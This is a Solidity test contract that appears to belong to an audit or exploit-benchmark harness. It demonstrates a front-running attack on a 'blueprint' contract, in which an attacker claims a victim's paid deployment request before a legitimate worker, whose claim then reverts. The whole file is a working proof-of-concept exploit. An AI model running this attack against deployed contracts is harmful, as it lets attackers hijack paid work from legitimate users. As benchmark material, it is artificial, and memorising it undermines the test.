// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L06_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createPaidRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            pid, proposal, address(0), "https://server.example", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address worker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // First paid request: legitimate worker claims it successfully (before probe).
        bytes32 pid1 = keccak256("project-one");
        bytes32 req1 = _createPaidRequest(victim, pid1, "proposal-one");
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid1, req1
        );
        vm.prank(worker);
        bool okBefore = _probe("workerClaimsIssued", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Second paid request: attacker claims it before any legitimate worker.
        bytes32 pid2 = keccak256("project-two");
        bytes32 req2 = _createPaidRequest(victim, pid2, "proposal-two");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Fresh legitimate worker claim on the second request must now revert.
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid2, req2
        );
        vm.prank(worker);
        bool okAfter = _probe("workerClaimsIssued", address(blueprint), data2);
        assertFalse(okAfter, "after probe should revert");
    }
}
